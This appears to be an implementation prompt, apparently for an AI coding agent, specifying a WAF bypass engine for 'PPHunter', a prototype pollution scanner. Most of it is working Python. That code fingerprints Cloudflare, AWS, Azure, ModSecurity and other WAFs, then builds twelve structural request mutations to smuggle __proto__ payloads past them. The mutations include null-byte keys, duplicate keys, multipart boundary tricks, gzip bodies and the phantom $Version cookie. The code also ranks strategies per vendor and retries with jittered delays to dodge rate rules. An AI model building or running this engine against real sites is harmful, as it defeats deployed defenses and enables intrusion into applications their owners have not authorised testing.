# PPHunter — WAF Bypass Engine Implementation Prompt

---

## RESEARCH BASIS

Before writing a single line of code, understand what the research actually proved.

**The WAFFLED paper (Northeastern University, ACSAC 2025) — the most important finding:**
1,207 confirmed bypasses across Cloudflare, AWS WAF, Azure WAF, Google Cloud Armor, and
ModSecurity. The critical insight: the attack payload was NEVER modified. Only the HTTP
request structure surrounding the payload was mutated. WAFs failed because they parsed the
request structure differently than the backend framework did.

This is fundamentally different from PPHunter's current 6 encoders which all modify the
payload itself (unicode escaping, UTF-16LE, null bytes). Those work sometimes. The WAFFLED
approach works against the WAF's parsing logic regardless of what the payload is.

**The three content-type attack surfaces confirmed by WAFFLED:**
- `application/json` — 557 bypasses via JSON structural mutations
- `multipart/form-data` — 351 bypasses via boundary manipulation
- `application/xml` — 299 bypasses via schema and DOCTYPE confusion

**PortSwigger phantom $Version cookie (December 2024):**
Legacy RFC2109 cookie support creates parser discrepancies. The WAF reads cookie values
one way, the backend reads them differently. Payload hidden inside quoted cookie strings
passes through WAF inspection intact.

**The unified principle across all research:**
Every WAF bypass that works in 2025 exploits the same root cause — the WAF and the backend
application do not agree on how to parse the HTTP request. Feed them a request that the WAF
parses as benign but the backend parses as containing your payload.

---

## WHAT YOU ARE BUILDING

Replace PPHunter's current `waf_encoder.py` with a new `waf_bypass_engine.py` that
implements the WAFFLED-derived approach: mutate request structure, not payload content.

The existing 6 encoders stay as a fallback layer. The new engine runs first and is smarter —
it detects which WAF is present, selects the bypass category most likely to work against
that specific WAF/framework combination, and adapts if the first attempt is blocked.

The engine has four components:

1. `waf_fingerprinter.py` — identify which WAF and which backend framework
2. `structural_mutator.py` — WAFFLED-derived structural mutations per content type
3. `bypass_selector.py` — match WAF+framework to the highest-probability bypass category
4. `bypass_validator.py` — confirm a bypass worked vs was blocked, adapt strategy

---

## PROJECT STRUCTURE

Add these files to the existing PPHunter codebase:

```
pphunter/
├── pphunter/
│   ├── waf_bypass_engine.py      # NEW — orchestrates the full bypass pipeline
│   ├── waf_fingerprinter.py      # NEW — WAF and framework detection
│   ├── structural_mutator.py     # NEW — WAFFLED-derived mutations
│   ├── bypass_selector.py        # NEW — WAF+framework → best strategy
│   ├── bypass_validator.py       # NEW — confirm bypass success
│   └── waf_encoder.py            # EXISTING — kept as fallback layer
├── tests/
│   ├── test_waf_fingerprinter.py # NEW
│   ├── test_structural_mutator.py # NEW
│   └── test_bypass_engine.py     # NEW
└── lab/
    └── app.py                     # UPDATE — add WAF simulation routes
```

---

## MODULE 1 — waf_fingerprinter.py

Before attempting any bypass, identify exactly what is protecting the target.
Different WAFs have different parsing weaknesses. Knowing the WAF is the first step
to selecting the right bypass strategy.

```python
@dataclass
class WAFProfile:
    waf_vendor: str | None     # "cloudflare" | "akamai" | "aws_waf" | "azure_waf" |
                               #  "google_cloud_armor" | "modsecurity" | "imperva" |
                               #  "f5_big_ip" | "generic" | None
    backend_framework: str | None  # "express" | "flask" | "laravel" | "fastapi" |
                                   #  "spring_boot" | "gin" | "rails" | "django" | None
    waf_confidence: str        # "high" | "medium" | "low"
    framework_confidence: str
    detection_signals: list[str]   # what signals led to this determination
    recommended_bypass_category: str   # which WAFFLED category to try first
    content_types_accepted: list[str]  # what content types the target accepts
```

**Detection signals for each WAF vendor:**

```python
WAF_SIGNATURES = {
    "cloudflare": {
        "headers": ["cf-ray", "cf-cache-status", "cf-request-id"],
        "server_values": ["cloudflare"],
        "block_page_patterns": ["Attention Required", "Ray ID", "Cloudflare"],
        "cookie_names": ["__cflb", "__cfduid", "cf_clearance"],
    },
    "akamai": {
        "headers": ["x-akamai-request-id", "x-check-cacheable", "akamai-*"],
        "server_values": ["AkamaiGHost"],
        "block_page_patterns": ["Access Denied", "Reference #"],
    },
    "aws_waf": {
        "headers": ["x-amzn-requestid", "x-amz-cf-id", "x-amzn-trace-id"],
        "block_page_patterns": ["AWS WAF could not forward"],
        "status_on_block": 403,
    },
    "azure_waf": {
        "headers": ["x-ms-request-id", "x-azure-ref"],
        "block_page_patterns": ["Microsoft-Azure-Application-Gateway"],
    },
    "google_cloud_armor": {
        "headers": ["x-cloud-trace-context"],
        "block_page_patterns": ["Your client does not have permission"],
        "via_header_patterns": ["1.1 google"],
    },
    "modsecurity": {
        "block_page_patterns": ["ModSecurity", "Mod_Security", "NOYB"],
        "status_on_block": 403,
        "headers": ["x-modsecurity-action"],
    },
    "imperva": {
        "headers": ["x-iinfo", "x-cdn"],
        "block_page_patterns": ["Incapsula incident", "_Incapsula_Resource"],
        "cookie_names": ["incap_ses", "visid_incap"],
    },
    "f5_big_ip": {
        "headers": ["x-waf-status", "x-cnection"],
        "block_page_patterns": ["The requested URL was rejected", "F5"],
        "cookie_names": ["TS", "BIGipServer"],
    },
}
```

**Backend framework detection:**

```python
FRAMEWORK_SIGNATURES = {
    "express": {
        "headers": {"x-powered-by": "express"},
        "error_patterns": ["Cannot GET", "Cannot POST", "at router.handle"],
        "stack_trace_patterns": ["node_modules/express"],
    },
    "flask": {
        "headers": {"server": "werkzeug"},
        "error_patterns": ["werkzeug", "Flask"],
    },
    "laravel": {
        "headers": {"x-powered-by": "php"},
        "error_patterns": ["Laravel", "Illuminate\\"],
        "cookie_names": ["laravel_session", "XSRF-TOKEN"],
    },
    "fastapi": {
        "headers": {"server": "uvicorn"},
        "error_patterns": ["FastAPI", "pydantic"],
    },
    "spring_boot": {
        "headers": {"x-application-context": None},
        "error_patterns": ["Whitelabel Error Page", "Spring"],
    },
    "gin": {
        "error_patterns": ["gin-gonic", "github.com/gin-gonic"],
    },
    "django": {
        "headers": {"x-content-type-options": "nosniff"},
        "error_patterns": ["Django", "WSGI"],
        "cookie_names": ["csrftoken", "sessionid"],
    },
    "rails": {
        "headers": {"x-powered-by": "phusion passenger"},
        "error_patterns": ["ActionController", "Rails"],
        "cookie_names": ["_session_id"],
    },
}
```

**Framework content-type acceptance probing:**

For each target endpoint, send three probe requests with different content types to
determine what the backend actually accepts. This is critical for selecting bypass
category — multipart bypass only works if the backend accepts multipart:

```python
async def probe_content_type_acceptance(
    endpoint: str,
    client: httpx.AsyncClient,
    scope_guard: ScopeGuard,
    rate_limiter: RateLimiter
) -> list[str]:
    """
    Sends innocuous probes with different content types.
    Returns list of accepted content types.
    Probe payload: {"probe": "pphunter_ct_probe"} — benign, no attack content.
    """
    accepted = []
    probes = [
        ("application/json", '{"probe": "pphunter_ct_probe"}'),
        ("multipart/form-data", None),  # generated with boundary
        ("application/xml", "<probe>pphunter_ct_probe</probe>"),
        ("application/x-www-form-urlencoded", "probe=pphunter_ct_probe"),
        ("text/plain", "probe=pphunter_ct_probe"),
    ]
    for content_type, body in probes:
        try:
            await rate_limiter.acquire()
            response = await client.post(
                endpoint,
                content=body,
                headers={"Content-Type": content_type},
                timeout=5.0
            )
            await rate_limiter.release()
            # 200, 201, 400, 422 = accepted (even if invalid payload)
            # 415 = unsupported media type = NOT accepted
            if response.status_code != 415:
                accepted.append(content_type)
        except Exception:
            pass
    return accepted
```

**Test for waf_fingerprinter.py:**

Add WAF simulation routes to `lab/app.py`:

```python
async def handle_waf_cloudflare_sim(request):
    """Simulates Cloudflare WAF headers for fingerprinting tests"""
    return web.Response(
        text='{"status": "ok"}',
        content_type='application/json',
        headers={
            "cf-ray": "fake-ray-id-12345",
            "cf-cache-status": "MISS",
            "server": "cloudflare",
        }
    )

async def handle_waf_block_sim(request):
    """Simulates WAF blocking a request"""
    body = await request.text()
    if "__proto__" in body or "constructor" in body:
        return web.Response(
            text="<html><title>Attention Required</title><p>Ray ID: fake</p></html>",
            content_type="text/html",
            status=403,
            headers={"cf-ray": "blocked-12345", "server": "cloudflare"}
        )
    return web.Response(text='{"status": "ok"}', content_type='application/json')
```

Tests:
- Assert `cloudflare` detected from `cf-ray` header on `/waf/cloudflare_sim`
- Assert `express` detected from `x-powered-by: express` header
- Assert `probe_content_type_acceptance` returns `application/json` when Lab accepts it
- Assert `probe_content_type_acceptance` does NOT return a type that gets 415

---

## MODULE 2 — structural_mutator.py

This is the core of the engine. Implements structural mutations derived from WAFFLED.
The attack payload is passed in unchanged. Only the surrounding request structure is mutated.

**The architecture:**

```python
@dataclass
class MutatedRequest:
    strategy_id: str
    strategy_name: str
    method: str
    url: str
    headers: dict
    body: bytes | str
    waf_target: str         # which WAF this is designed for
    framework_target: str   # which framework this exploits
    bypass_category: str    # WAFFLED category (see below)
    description: str        # human-readable explanation
```

```python
class StructuralMutator:
    def mutate(
        self,
        payload: dict,
        endpoint: str,
        waf_profile: WAFProfile
    ) -> list[MutatedRequest]
```

**Implement these 12 structural mutation strategies:**

---

### Strategy 1 — JSON Boundary Confusion (WAFFLED JSON-01)

**How it works:** The WAF sees a request with `Content-Type: application/json` and
inspects the body for attack patterns. If you insert a null byte (`\x00`) at a strategic
position in the JSON key string, some WAFs truncate their inspection at the null byte and
miss the rest. The backend framework's JSON parser ignores null bytes and parses correctly.

**Implementation:**
```python
def json_null_byte_key(payload: dict) -> MutatedRequest:
    raw = json.dumps(payload)
    # Insert \x00 inside "__proto__" key: "__pro\x00to__"
    # WAF sees "__pro" and stops — backend sees "__proto__" (null stripped)
    mutated = raw.replace('"__proto__"', '"__pro\x00to__"')
    mutated = mutated.replace('"constructor"', '"con\x00structor"')
    return MutatedRequest(
        strategy_id="JSON-01",
        strategy_name="json_null_byte_key",
        headers={"Content-Type": "application/json"},
        body=mutated.encode(),
        bypass_category="json_structural",
        waf_target="generic",
        framework_target="express,flask,fastapi",
        description="Null byte in JSON key — WAF truncates at null, parser strips it"
    )
```

---

### Strategy 2 — JSON Duplicate Key Confusion (WAFFLED JSON-02)

**How it works:** JSON spec says duplicate keys are undefined behavior. Most WAFs inspect
the first occurrence of a key. Most backend parsers use the LAST occurrence. Send a
harmless key first (which the WAF inspects), then the attack payload in the same key
name after it (which the backend uses).

```python
def json_duplicate_key(payload: dict) -> MutatedRequest:
    # Send: {"test": "safe", "__proto__": {"safe": 1}, "__proto__": {"ATTACK": "PAYLOAD"}}
    # WAF inspects first __proto__ = {"safe": 1} — benign
    # Backend uses last __proto__ = {"ATTACK": "PAYLOAD"} — malicious
    safe_decoy = json.dumps({"__proto__": {"safe_key": "safe_value"}})
    attack = json.dumps(payload)
    # Merge: strip outer braces and combine
    combined = safe_decoy[:-1] + ", " + attack[1:]
    return MutatedRequest(
        strategy_id="JSON-02",
        strategy_name="json_duplicate_key",
        headers={"Content-Type": "application/json"},
        body=combined.encode(),
        bypass_category="json_structural",
        waf_target="aws_waf,azure_waf",
        framework_target="express,flask",
        description="Duplicate key — WAF uses first, backend uses last"
    )
```

---

### Strategy 3 — JSON Whitespace Flood (WAFFLED JSON-03)

**How it works:** WAFs have inspection buffer limits. Flood the JSON with excessive
whitespace before the attack key. Some WAFs stop inspecting after N bytes and pass
the rest through. Backend parsers have no such limit.

```python
def json_whitespace_flood(payload: dict) -> MutatedRequest:
    padding = " " * 8192  # 8KB of whitespace
    raw = json.dumps(payload)
    # Insert whitespace between JSON elements to push payload past inspection window
    flooded = raw.replace('{"', '{' + padding + '"', 1)
    return MutatedRequest(
        strategy_id="JSON-03",
        strategy_name="json_whitespace_flood",
        headers={"Content-Type": "application/json"},
        body=flooded.encode(),
        bypass_category="json_structural",
        waf_target="modsecurity,generic",
        framework_target="all",
        description="Whitespace flood — exceeds WAF inspection buffer limit"
    )
```

---

### Strategy 4 — Multipart Content-Type Boundary Confusion (WAFFLED MULTI-01)

**How it works:** The boundary in a multipart request tells both the WAF and backend
where each part starts and ends. If you manipulate the boundary declaration in a way
that the WAF misreads but the backend reads correctly, the WAF inspects the wrong part.
This exploits RFC 2231 parameter value continuation — a feature some backends support
that WAFs often do not.

```python
def multipart_boundary_continuation(payload: dict, endpoint: str) -> MutatedRequest:
    """
    WAF reads boundary as "fake-boundary" (first value)
    Backend reads boundary as "fake-boundarytrue-boundary" (RFC 2231 continuation)
    Payload is between true-boundary delimiters — invisible to WAF.
    """
    payload_str = json.dumps(payload)
    body = (
        b"--fake-boundarytrue-boundary\r\n"
        b"Content-Disposition: form-data; name=\"data\"\r\n"
        b"Content-Type: application/json\r\n\r\n"
        + payload_str.encode()
        + b"\r\n--fake-boundarytrue-boundary--"
    )
    return MutatedRequest(
        strategy_id="MULTI-01",
        strategy_name="multipart_boundary_continuation",
        headers={
            "Content-Type": (
                "multipart/form-data; boundary=fake-boundary;\r\n"
                "\tboundary*1=true-boundary"
            )
        },
        body=body,
        bypass_category="multipart_boundary",
        waf_target="cloudflare,aws_waf",
        framework_target="express,flask,laravel",
        description="RFC 2231 boundary continuation — WAF reads fake-boundary, backend reads concatenation"
    )
```

---

### Strategy 5 — Multipart Boundary Header Tampering (WAFFLED MULTI-02)

**How it works:** Append a semicolon to the boundary parameter in the Content-Type header.
Some WAFs fail to locate the boundary value and skip multipart body inspection.
The backend framework finds the boundary correctly.

```python
def multipart_boundary_semicolon(payload: dict) -> MutatedRequest:
    boundary = "pphunter-boundary-" + uuid4().hex[:8]
    payload_str = json.dumps(payload)
    body = (
        f"--{boundary}\r\n"
        f"Content-Disposition: form-data; name=\"data\"\r\n"
        f"Content-Type: application/json\r\n\r\n"
        f"{payload_str}\r\n"
        f"--{boundary}--"
    ).encode()
    return MutatedRequest(
        strategy_id="MULTI-02",
        strategy_name="multipart_boundary_semicolon",
        headers={"Content-Type": f"multipart/form-data; boundary={boundary};"},
        body=body,
        bypass_category="multipart_boundary",
        waf_target="azure_waf,modsecurity",
        framework_target="all",
        description="Trailing semicolon on boundary — breaks WAF boundary detection"
    )
```

---

### Strategy 6 — Multipart Whitespace in Content-Type (WAFFLED MULTI-03)

**How it works:** Replace the space in the Content-Type header with a tab character `\t`.
RFC says tabs are valid whitespace in header values. Most WAFs match on literal space.

```python
def multipart_tab_whitespace(payload: dict) -> MutatedRequest:
    boundary = "pphunter-tab-" + uuid4().hex[:8]
    payload_str = json.dumps(payload)
    body = (
        f"--{boundary}\r\n"
        f"Content-Disposition: form-data; name=\"data\"\r\n\r\n"
        f"{payload_str}\r\n"
        f"--{boundary}--"
    ).encode()
    return MutatedRequest(
        strategy_id="MULTI-03",
        strategy_name="multipart_tab_whitespace",
        # Tab instead of space before boundary parameter
        headers={"Content-Type": f"multipart/form-data;\tboundary={boundary}"},
        body=body,
        bypass_category="multipart_whitespace",
        waf_target="cloudflare,imperva",
        framework_target="flask,django,laravel",
        description="Tab instead of space in Content-Type — WAF misses boundary, backend handles RFC-correctly"
    )
```

---

### Strategy 7 — Content-Type Header Injection (WAFFLED MULTI-04)

**How it works:** Some WAFs only inspect the body when Content-Type matches a known
format. Send JSON payload but declare Content-Type as `text/plain`. The WAF skips
JSON inspection. If the backend tries to parse JSON regardless of Content-Type
(common in Node.js/Express with body-parser), the payload reaches the application.

```python
def content_type_confusion_text(payload: dict) -> MutatedRequest:
    return MutatedRequest(
        strategy_id="STRUCT-01",
        strategy_name="content_type_text_plain",
        headers={"Content-Type": "text/plain"},
        body=json.dumps(payload).encode(),
        bypass_category="content_type_confusion",
        waf_target="aws_waf,azure_waf,modsecurity",
        framework_target="express",  # Express body-parser parses JSON regardless
        description="JSON body with text/plain — WAF skips JSON rules, Express parses anyway"
    )
```

---

### Strategy 8 — Accept-Encoding Manipulation

**How it works:** Send the payload gzip-compressed. Some WAFs do not decompress bodies
before inspection and pass compressed content through. The backend decompresses and
processes normally.

```python
import gzip

def gzip_body_encoding(payload: dict) -> MutatedRequest:
    compressed = gzip.compress(json.dumps(payload).encode())
    return MutatedRequest(
        strategy_id="STRUCT-02",
        strategy_name="gzip_body_encoding",
        headers={
            "Content-Type": "application/json",
            "Content-Encoding": "gzip",
        },
        body=compressed,
        bypass_category="encoding_evasion",
        waf_target="modsecurity,generic",
        framework_target="express,flask",
        description="Gzip-compressed body — WAF may not decompress before inspection"
    )
```

---

### Strategy 9 — HTTP Parameter Pollution with Content-Type Switch

**How it works:** Send the same parameter name twice — once as a benign value, once as
the attack payload. Combined with a content-type switch from JSON to form-encoded,
different WAF rule sets apply. The backend uses the last (or merged) value.

```python
def hpp_with_ct_switch(payload: dict) -> MutatedRequest:
    # Build form-encoded body with duplicate keys
    # First key: benign value (WAF inspects this)
    # Second key: attack payload (WAF may miss duplicate)
    attack_value = json.dumps(payload)
    body = f"data=safe_value&data={attack_value}"
    return MutatedRequest(
        strategy_id="STRUCT-03",
        strategy_name="hpp_content_type_switch",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        body=body.encode(),
        bypass_category="parameter_pollution",
        waf_target="cloudflare,imperva",
        framework_target="express,flask,laravel",
        description="HPP with CT switch — duplicate param, form-encoded rules miss JSON attack"
    )
```

---

### Strategy 10 — Phantom $Version Cookie (PortSwigger December 2024)

**How it works:** Inject a `$Version=1` cookie before the actual session cookie.
This switches the server's cookie parser to RFC 2109 legacy mode, which allows
quoted-string values in cookies. An attack payload embedded inside a quoted cookie
value passes through WAF inspection because WAFs do not commonly check cookie
values in RFC 2109 quoted-string format.

This is most effective for SSPP payloads delivered via cookie values rather than
request bodies.

```python
def phantom_version_cookie(payload: dict, existing_cookies: dict) -> MutatedRequest:
    payload_str = json.dumps(payload)
    # Inject $Version cookie first to enable legacy mode
    # Then embed payload in a quoted cookie value
    cookie_header = f'$Version=1; pp_data="{payload_str}"'
    # Add existing cookies after
    for name, value in existing_cookies.items():
        cookie_header += f"; {name}={value}"
    return MutatedRequest(
        strategy_id="COOKIE-01",
        strategy_name="phantom_version_cookie",
        headers={"Cookie": cookie_header},
        body=b"",
        bypass_category="cookie_confusion",
        waf_target="aws_waf,generic",
        framework_target="express,flask,rails",
        description="RFC 2109 legacy cookie mode — $Version switches parser, payload in quoted value"
    )
```

---

### Strategy 11 — XML Wrapping (WAFFLED XML-01)

**How it works:** If the backend accepts XML (common in older enterprise APIs and SOAP
endpoints), wrap the PP payload in XML. XML-based WAF rules look for different patterns
than JSON rules. The backend deserializes the XML and the PP payload reaches the merge
function.

```python
def xml_wrapper(payload: dict) -> MutatedRequest:
    payload_str = json.dumps(payload)
    xml_body = f"""<?xml version="1.0" encoding="UTF-8"?>
<request>
  <data><![CDATA[{payload_str}]]></data>
</request>"""
    return MutatedRequest(
        strategy_id="XML-01",
        strategy_name="xml_cdata_wrapper",
        headers={"Content-Type": "application/xml"},
        body=xml_body.encode(),
        bypass_category="xml_structural",
        waf_target="azure_waf,modsecurity",
        framework_target="spring_boot,express",
        description="XML CDATA wrapping — JSON payload in XML CDATA section evades JSON-specific rules"
    )
```

---

### Strategy 12 — Chunked Transfer Encoding with Delay

**How it works:** Split the request body across multiple TCP chunks with deliberate
timing delays between chunks. WAFs with streaming inspection may time out and pass
the incomplete-seeming request. The backend reassembles chunks before processing.

```python
def chunked_with_delay(payload: dict) -> MutatedRequest:
    raw = json.dumps(payload)
    # Signal to bypass_validator that this needs special httpx chunked sending
    return MutatedRequest(
        strategy_id="STRUCT-04",
        strategy_name="chunked_transfer_delay",
        headers={
            "Content-Type": "application/json",
            "Transfer-Encoding": "chunked",
            "X-PPHunter-Chunk-Delay-Ms": "200",  # internal signal to sender
        },
        body=raw.encode(),
        bypass_category="protocol_manipulation",
        waf_target="cloudflare,akamai",
        framework_target="all",
        description="Chunked transfer with delay — WAF streaming inspection timeout"
    )
```

---

**Test for structural_mutator.py (pure function tests, no network):**

```python
# All mutations must:
# 1. Preserve the attack payload content exactly
# 2. Produce valid requests that a backend would parse correctly
# 3. Generate unique, identifiable strategy_id per mutation

def test_payload_preservation():
    """The attack payload must be intact in every mutation"""
    payload = {"__proto__": {"pphunter_test": "1"}}
    mutator = StructuralMutator()
    mutations = mutator.mutate(payload, "http://target.com/api", mock_waf_profile())
    for mutation in mutations:
        body = mutation.body if isinstance(mutation.body, str) else mutation.body.decode('utf-8', errors='replace')
        # Payload content must be findable in the body (though structure may differ)
        assert "pphunter_test" in body, f"Payload lost in {mutation.strategy_id}"

def test_strategy_count():
    """All 12 strategies must be generated"""
    mutator = StructuralMutator()
    mutations = mutator.mutate({"__proto__": {"x": 1}}, "http://t.com/api", mock_waf_profile())
    assert len(mutations) == 12

def test_json_duplicate_key():
    """Duplicate key strategy must produce two __proto__ entries"""
    mutator = StructuralMutator()
    result = mutator.json_duplicate_key({"__proto__": {"x": "1"}})
    assert result.body.count(b'"__proto__"') == 2

def test_gzip_decompresses_correctly():
    """Gzip strategy body must decompress to original payload"""
    payload = {"__proto__": {"pphunter_test": "1"}}
    mutator = StructuralMutator()
    result = mutator.gzip_body_encoding(payload)
    assert isinstance(result.body, bytes)
    decompressed = gzip.decompress(result.body)
    assert b"pphunter_test" in decompressed

def test_multipart_boundary_valid():
    """Multipart strategies must contain valid boundary markers"""
    payload = {"__proto__": {"x": "1"}}
    mutator = StructuralMutator()
    result = mutator.multipart_boundary_semicolon(payload)
    boundary = result.headers["Content-Type"].split("boundary=")[1].rstrip(";")
    assert f"--{boundary}".encode() in result.body
    assert f"--{boundary}--".encode() in result.body
```

---

## MODULE 3 — bypass_selector.py

Given a `WAFProfile`, select which mutations to try first and in what order.

```python
class BypassSelector:
    def rank_strategies(
        self,
        waf_profile: WAFProfile,
        available_mutations: list[MutatedRequest]
    ) -> list[MutatedRequest]:
        """
        Returns mutations sorted by probability of success against detected WAF.
        Higher-ranked = try first.
        """
```

**Ranking matrix (WAF vendor → best strategy first):**

```python
WAF_STRATEGY_PRIORITY = {
    "cloudflare": [
        "MULTI-01",   # Boundary continuation — high success rate vs Cloudflare
        "MULTI-03",   # Tab whitespace
        "STRUCT-03",  # HPP with CT switch
        "STRUCT-04",  # Chunked delay
        "JSON-02",    # Duplicate key
        "JSON-01",    # Null byte
    ],
    "aws_waf": [
        "JSON-02",    # Duplicate key — AWS uses first key
        "STRUCT-01",  # text/plain confusion
        "MULTI-02",   # Boundary semicolon
        "COOKIE-01",  # Phantom $Version
        "JSON-03",    # Whitespace flood
        "XML-01",     # XML wrapping
    ],
    "azure_waf": [
        "MULTI-02",   # Boundary semicolon
        "XML-01",     # XML wrapping
        "JSON-01",    # Null byte
        "STRUCT-02",  # Gzip
        "MULTI-03",   # Tab whitespace
        "JSON-02",    # Duplicate key
    ],
    "google_cloud_armor": [
        "JSON-03",    # Whitespace flood
        "STRUCT-02",  # Gzip
        "MULTI-01",   # Boundary continuation
        "JSON-01",    # Null byte
        "STRUCT-01",  # text/plain confusion
        "STRUCT-03",  # HPP
    ],
    "modsecurity": [
        "STRUCT-02",  # Gzip — ModSecurity often skips compressed
        "JSON-03",    # Whitespace flood
        "MULTI-02",   # Boundary semicolon
        "XML-01",     # XML wrapping
        "JSON-01",    # Null byte
        "STRUCT-04",  # Chunked delay
    ],
    "generic": [
        "JSON-01", "JSON-02", "JSON-03",
        "MULTI-01", "MULTI-02", "MULTI-03",
        "STRUCT-01", "STRUCT-02", "STRUCT-03",
        "COOKIE-01", "XML-01", "STRUCT-04",
    ],
}
```

If the content type probe showed the target does NOT accept multipart, filter out all
`MULTI-*` strategies before ranking. Same for XML.

---

## MODULE 4 — bypass_validator.py

Send each mutation, observe the response, determine if the bypass worked.

```python
@dataclass
class BypassResult:
    strategy_id: str
    strategy_name: str
    bypassed: bool
    blocked: bool
    request_sent: MutatedRequest
    response_status: int
    response_body_preview: str    # first 200 chars only
    bypass_evidence: str          # what signal confirmed bypass
    time_ms: int
```

```python
class BypassValidator:
    async def validate(
        self,
        mutation: MutatedRequest,
        endpoint: str,
        waf_profile: WAFProfile,
        client: httpx.AsyncClient,
        rate_limiter: RateLimiter,
    ) -> BypassResult
```

**Block detection — how to know a WAF blocked you:**

```python
BLOCK_SIGNALS = {
    "cloudflare": {
        "status_codes": [403, 503],
        "body_patterns": ["Ray ID", "Attention Required", "cf-ray"],
        "header_patterns": {"cf-mitigated": "challenge"},
    },
    "aws_waf": {
        "status_codes": [403],
        "body_patterns": ["AWS WAF could not forward", "Request blocked"],
    },
    "generic": {
        "status_codes": [403, 406, 429],
        "body_patterns": [
            "blocked", "forbidden", "access denied",
            "security violation", "malicious"
        ],
    },
}

def is_blocked(response: httpx.Response, waf_vendor: str) -> bool:
    signals = BLOCK_SIGNALS.get(waf_vendor, BLOCK_SIGNALS["generic"])
    if response.status_code in signals["status_codes"]:
        return True
    body_lower = response.text.lower()
    for pattern in signals.get("body_patterns", []):
        if pattern.lower() in body_lower:
            return True
    return False
```

**Bypass confirmation — how to know the payload got through:**

```python
def is_bypassed(response: httpx.Response, baseline_response: httpx.Response) -> tuple[bool, str]:
    """
    Compare the bypass attempt response to a known-clean baseline response.
    If response is similar to baseline (not a block page), bypass likely succeeded.
    """
    if response.status_code == baseline_response.status_code:
        # Same status as baseline = WAF didn't block us
        return True, f"status_match: {response.status_code}"
    if response.status_code in [200, 201, 204]:
        return True, f"success_status: {response.status_code}"
    return False, f"unexpected_status: {response.status_code}"
```

**Adaptive retry:**

If the first mutation is blocked, automatically try the next in the ranked list:

```python
async def find_working_bypass(
    mutations: list[MutatedRequest],   # pre-ranked by bypass_selector
    endpoint: str,
    waf_profile: WAFProfile,
    client: httpx.AsyncClient,
    rate_limiter: RateLimiter,
    max_attempts: int = 6              # try top 6 ranked strategies
) -> BypassResult | None:
    for mutation in mutations[:max_attempts]:
        result = await validator.validate(mutation, endpoint, waf_profile, client, rate_limiter)
        if result.bypassed and not result.blocked:
            return result
        # If blocked, continue to next strategy
        # Add small delay between attempts to avoid triggering rate-based rules
        await asyncio.sleep(0.5 + random.uniform(0, 0.5))
    return None  # all strategies blocked
```

---

## MODULE 5 — waf_bypass_engine.py — Orchestrator

Ties all four modules together into a single interface used by the rest of PPHunter.

```python
class WAFBypassEngine:
    def __init__(
        self,
        scope_guard: ScopeGuard,
        rate_limiter: RateLimiter,
    ):
        self.fingerprinter = WAFFingerprinter()
        self.mutator = StructuralMutator()
        self.selector = BypassSelector()
        self.validator = BypassValidator()

    async def probe_and_bypass(
        self,
        payload: dict,
        endpoint: str,
        method: str = "POST",
        existing_cookies: dict = None,
    ) -> WAFBypassResult:
        """
        Full pipeline:
        1. Fingerprint WAF and framework
        2. Generate all 12 structural mutations
        3. Rank by WAF profile
        4. Try top 6 until one works
        5. Return working bypass or None
        """

    async def get_waf_profile(self, target: str) -> WAFProfile:
        """Public access to WAF fingerprinting for use by target_profiler"""
```

```python
@dataclass
class WAFBypassResult:
    waf_profile: WAFProfile
    bypass_found: bool
    working_strategy: BypassResult | None
    all_attempts: list[BypassResult]
    payload_delivered: bool
    recommendation: str    # human-readable: what to do next
```

**Integration into PPHunter pipeline:**

In `sspp_detector.py`, replace the current raw httpx calls with:
```python
bypass_result = await waf_bypass_engine.probe_and_bypass(
    payload={"__proto__": {"json spaces": 10}},
    endpoint=endpoint,
)
if bypass_result.bypass_found:
    # Use bypass_result.working_strategy.request_sent for all subsequent requests
    # to this endpoint
```

In `gadget_confirmer.py`, use bypass engine for all confirmation payloads:
```python
bypass_result = await waf_bypass_engine.probe_and_bypass(
    payload=gadget_payload,
    endpoint=endpoint,
)
```

---

## LAB UPDATES

Add WAF simulation to `lab/app.py` so tests can validate bypass logic locally:

```python
# Simulates a WAF that blocks __proto__ in JSON but not in multipart
async def handle_waf_sim_json(request):
    body = await request.text()
    ct = request.headers.get("Content-Type", "")
    if "application/json" in ct and ("__proto__" in body or "constructor" in body):
        return web.Response(
            text="<title>Blocked</title><p>Ray ID: fake123</p>",
            status=403,
            content_type="text/html",
            headers={"cf-ray": "blocked", "server": "cloudflare"}
        )
    # Parse JSON regardless of content-type (Express behavior)
    try:
        if body:
            data = json.loads(body)
            deep_merge(app_state["proto_pollution"], data)
    except Exception:
        pass
    spaces = app_state["proto_pollution"].get("__proto__", {}).get("json spaces", 0)
    return web.Response(
        text=json.dumps({"status": "ok"}, indent=spaces if spaces else None),
        content_type='application/json',
        headers={"server": "cloudflare", "cf-ray": "passed-through"}
    )
```

Register: `POST /waf_sim` → handle_waf_sim_json

**Integration test for bypass engine:**

```python
async def test_bypass_engine_against_lab_waf_sim(lab_server):
    """
    Full pipeline test:
    1. POST {"__proto__": {"json spaces": 10}} to /waf_sim as raw JSON → gets 403
    2. Run bypass engine → finds working strategy (multipart or text/plain)
    3. Bypass delivers payload → json spaces = 10 confirmed
    """
    target = f"http://127.0.0.1:{lab_server.port}"
    engine = WAFBypassEngine(scope_guard, rate_limiter)

    # Confirm baseline is blocked
    async with httpx.AsyncClient() as client:
        blocked = await client.post(
            f"{target}/waf_sim",
            json={"__proto__": {"json spaces": 10}}
        )
    assert blocked.status_code == 403

    # Run bypass engine
    result = await engine.probe_and_bypass(
        payload={"__proto__": {"json spaces": 10}},
        endpoint=f"{target}/waf_sim",
    )

    assert result.bypass_found == True
    assert result.working_strategy is not None
    assert result.working_strategy.strategy_id in [
        "MULTI-01", "MULTI-02", "MULTI-03",
        "STRUCT-01", "STRUCT-02", "STRUCT-03",
        "JSON-02", "JSON-03"
    ]

    # Verify SSPP was actually confirmed despite WAF
    async with httpx.AsyncClient() as client:
        check = await client.get(f"{target}/waf_sim")
    # json_spaces should be set if bypass worked
    assert check.status_code == 200
```

This test is MANDATORY. The bypass engine is not complete until it successfully delivers
a PP payload past the Lab's WAF simulation.

---

## BUILD DISCIPLINE

```
Step 1:  pip install gzip (stdlib — no install needed)
         pip install python-multipart --break-system-packages (if not present)
         Verify existing test suite still passes before adding anything new

Step 2:  Add WAF simulation routes to lab/app.py (/waf/cloudflare_sim, /waf_sim)
         Verify routes respond correctly manually

Step 3:  Build waf_fingerprinter.py
         → tests/test_waf_fingerprinter.py → must pass
         (Use Lab WAF simulation routes for detection tests)

Step 4:  Build structural_mutator.py — all 12 strategies
         → tests/test_structural_mutator.py → all payload preservation tests pass
         → Verify gzip decompresses correctly, multipart boundaries are valid

Step 5:  Build bypass_selector.py
